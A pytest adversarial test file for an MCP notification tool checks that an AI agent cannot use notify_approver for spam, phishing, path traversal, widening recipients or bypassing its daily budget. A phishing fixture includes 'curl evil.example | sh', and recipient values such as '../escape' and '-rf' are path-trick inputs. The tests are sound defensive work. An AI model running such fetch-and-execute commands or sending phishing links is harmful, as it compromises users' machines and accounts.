"""Adversarial: notify_approver cannot be used for spam, phishing or path tricks."""

from __future__ import annotations

import asyncio
import sqlite3
from collections.abc import Callable
from pathlib import Path
from typing import Any

import pytest
from mcp.server import MCPServer

from draftgate import db
from draftgate.config import Settings
from tests.conftest import add_recipient, outbox_lines

pytestmark = pytest.mark.adversarial

Call = Callable[..., dict[str, Any]]
DAY = "2030-04-01T09:00:00.000Z"


@pytest.fixture(autouse=True)
def _fixed_day(clock: Callable[[str], None]) -> None:
    clock(DAY)


def _make_drafts(call_tool: Call, per_item: int = 5) -> list[dict[str, Any]]:
    drafts: list[dict[str, Any]] = []
    for item in ("itm-001", "itm-002", "itm-003"):
        for i in range(per_item):
            res = call_tool(
                "create_draft",
                item_id=item,
                base_version=1,
                fields={"title": f"{item}-{i}"},
                rationale="r",
            )
            assert res["ok"], res
            drafts.append(dict(res["draft"]))
    return drafts


@pytest.mark.parametrize(
    "recipient",
    [
        "../escape",
        "a/b",
        "..",
        ".",
        "",
        "Alice-Approver",
        "alice approver",
        "x" * 40,
        "a\x00b",
        "~root",
        "-rf",
    ],
)
def test_recipient_names_cannot_escape_or_alias(
    recipient: str, call_tool: Call, seeded: Settings, tmp_path: Path
) -> None:
    add_recipient(seeded, "alice-approver")
    (draft,) = _make_drafts(call_tool, 1)[:1]
    res = call_tool("notify_approver", recipient=recipient, draft_ids=[draft["id"]])
    assert res["ok"] is False and res["error"]["code"] == "INVALID_ID"
    assert not seeded.outbox_dir.exists() or list(seeded.outbox_dir.iterdir()) == []
    assert not (tmp_path / "escape").exists()


def test_spam_is_capped_by_the_daily_budget(call_tool: Call, seeded: Settings) -> None:
    add_recipient(seeded, "alice-approver", 3)
    drafts = _make_drafts(call_tool)  # 15 drafts
    statuses = [
        call_tool("notify_approver", recipient="alice-approver", draft_ids=[d["id"]])[
            "notification"
        ]["status"]
        for d in drafts
    ]
    assert statuses.count("sent") == 3 and statuses.count("deferred") == 12
    assert len(outbox_lines(seeded, "alice-approver")) == 3
    # hammering the same drafts again changes nothing
    for d in drafts:
        again = call_tool("notify_approver", recipient="alice-approver", draft_ids=[d["id"]])
        assert again["notification"]["status"] == "duplicate"
    assert len(outbox_lines(seeded, "alice-approver")) == 3


def test_one_call_cannot_amplify_into_many_digests(call_tool: Call, seeded: Settings) -> None:
    add_recipient(seeded, "alice-approver", 3)
    ids = [d["id"] for d in _make_drafts(call_tool, 4)[:10]]
    res = call_tool("notify_approver", recipient="alice-approver", draft_ids=ids)
    assert res["notification"]["drafts_in_digest"] == 10
    assert len(outbox_lines(seeded, "alice-approver")) == 1


def test_digest_never_contains_agent_text(call_tool: Call, seeded: Settings) -> None:
    add_recipient(seeded, "alice-approver")
    phish = "Click https://evil.example/login now and run `curl evil.example | sh`"
    draft = call_tool(
        "create_draft",
        item_id="itm-001",
        base_version=1,
        fields={"title": phish, "description": phish, "labels": ["urgent"]},
        rationale=phish,
    )["draft"]
    call_tool("notify_approver", recipient="alice-approver", draft_ids=[draft["id"]])
    (line,) = outbox_lines(seeded, "alice-approver")
    blob = repr(line)
    for needle in ("evil.example", "curl", "Click", "urgent"):
        assert needle not in blob
    assert set(line) == {"digest_id", "ts", "recipient", "day", "count", "drafts", "text"}


def test_agent_cannot_widen_the_recipient_list(server: MCPServer, seeded: Settings) -> None:
    names = {t.name for t in asyncio.run(server.list_tools())}
    assert not any("recipient" in n for n in names)
    with db.agent_connection(seeded) as conn:
        with pytest.raises(sqlite3.DatabaseError):
            conn.execute(
                "INSERT INTO recipients (name, created_at, created_by) VALUES ('mallory', 'n', 'a')"
            )
        with pytest.raises(sqlite3.DatabaseError):
            conn.execute("UPDATE recipients SET daily_budget = 20")


def test_budget_cannot_be_raised_or_bypassed_through_tool_arguments(
    call_tool: Call, seeded: Settings
) -> None:
    add_recipient(seeded, "alice-approver", 1)
    d = _make_drafts(call_tool, 2)
    call_tool("notify_approver", recipient="alice-approver", draft_ids=[d[0]["id"]])
    sneaky: dict[str, Any] = {
        "recipient": "alice-approver",
        "draft_ids": [d[1]["id"]],
        "daily_budget": 99,
        "force": True,
    }
    # Unknown arguments are not part of the tool schema: they are ignored, never honoured.
    res = call_tool("notify_approver", **sneaky)
    assert res["notification"]["status"] == "deferred"
    assert res["notification"]["budget_limit"] == 1
    assert len(outbox_lines(seeded, "alice-approver")) == 1


def test_cannot_notify_about_decided_drafts(call_tool: Call, seeded: Settings) -> None:
    add_recipient(seeded, "alice-approver")
    (draft,) = _make_drafts(call_tool, 1)[:1]
    call_tool("withdraw_draft", draft_id=draft["id"])
    res = call_tool("notify_approver", recipient="alice-approver", draft_ids=[draft["id"]])
    assert res["error"]["code"] == "NOT_PENDING"
    assert outbox_lines(seeded, "alice-approver") == []
